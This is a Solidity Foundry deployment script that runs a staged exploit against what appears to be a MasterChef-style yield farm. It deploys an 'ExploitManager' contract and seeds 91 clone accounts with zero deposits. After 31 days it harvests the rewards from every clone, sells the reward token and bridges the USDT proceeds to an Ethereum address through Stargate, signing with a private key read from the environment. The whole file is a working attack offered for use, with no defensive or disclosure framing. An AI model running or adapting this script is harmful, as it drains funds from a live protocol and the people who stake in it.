// SPDX-License-Identifier: MIT
pragma solidity 0.8.20;

import { ExploitManager, IERC20 } from "../src/ExploitManager.sol";

interface Vm {
    function envUint(string calldata) external view returns (uint256);
    function envString(string calldata) external view returns (string memory);
    function envAddress(string calldata) external view returns (address);
    function envOr(string calldata, uint256) external view returns (uint256);
    function addr(uint256) external view returns (address);
    function startBroadcast(uint256 privateKey) external;
    function stopBroadcast() external;
}

/*
 * Guarded phase runner.
 * PHASE=deploy   : deploy ExploitManager (gas only)
 * PHASE=seed     : deploy 91 SeedUser clones that call MasterChef.deposit(2,0) (T0)
 * PHASE=harvest  : at >= T0 + 31 days, swap 50 USDT -> M, harvest all seeds,
 *                  sell M, pay ~112 KAVA Stargate fee, bridge USDT to Ethereum eid 30101
 *
 * Dry-run is the default in run.sh. Broadcast requires CONFIRM_BROADCAST=YES and --broadcast.
 */
contract Run {
    Vm constant vm = Vm(address(uint160(uint256(keccak256("hevm cheat code")))));
    address constant USDT = 0x919C1c267BC06a7039e03fcc2eF738525769109c;

    event PhaseResult(string phase, address manager, address owner, uint256 v1, uint256 v2);

    function run() external {
        uint256 pk = vm.envUint("PRIVATE_KEY");
        string memory rpc = vm.envString("RPC_URL");
        require(bytes(rpc).length > 0, "RPC_URL empty");
        address owner = vm.addr(pk);
        string memory phase = vm.envString("PHASE");

        if (keccak256(bytes(phase)) == keccak256(bytes("deploy"))) {
            vm.startBroadcast(pk);
            ExploitManager m = new ExploitManager();
            vm.stopBroadcast();
            emit PhaseResult("deploy", address(m), owner, 0, 0);
        } else if (keccak256(bytes(phase)) == keccak256(bytes("seed"))) {
            address payable manager = payable(vm.envAddress("MANAGER"));
            require(manager != address(0), "MANAGER required");
            uint256 count = vm.envOr("SEED_COUNT", 91);
            vm.startBroadcast(pk);
            ExploitManager(manager).seed(count);
            vm.stopBroadcast();
            emit PhaseResult("seed", manager, owner, count, ExploitManager(manager).readyAt());
        } else if (keccak256(bytes(phase)) == keccak256(bytes("harvest"))) {
            address payable manager = payable(vm.envAddress("MANAGER"));
            require(manager != address(0), "MANAGER required");
            address recipient = vm.envAddress("ETH_RECIPIENT");
            require(recipient != address(0), "ETH_RECIPIENT required");
            uint256 usdtAmount = vm.envOr("USDT_AMOUNT", 50_000000);
            uint32 dstEid = uint32(vm.envOr("DST_EID", 30101));
            vm.startBroadcast(pk);
            IERC20(USDT).approve(manager, usdtAmount);
            ExploitManager(manager).harvestAndBridge(
                usdtAmount,
                dstEid,
                bytes32(uint256(uint160(recipient)))
            );
            vm.stopBroadcast();
            emit PhaseResult(
                "harvest",
                manager,
                recipient,
                ExploitManager(manager).lastBridgeAmount(),
                ExploitManager(manager).lastStargateFee()
            );
        } else {
            revert("PHASE must be deploy|seed|harvest");
        }
    }
}
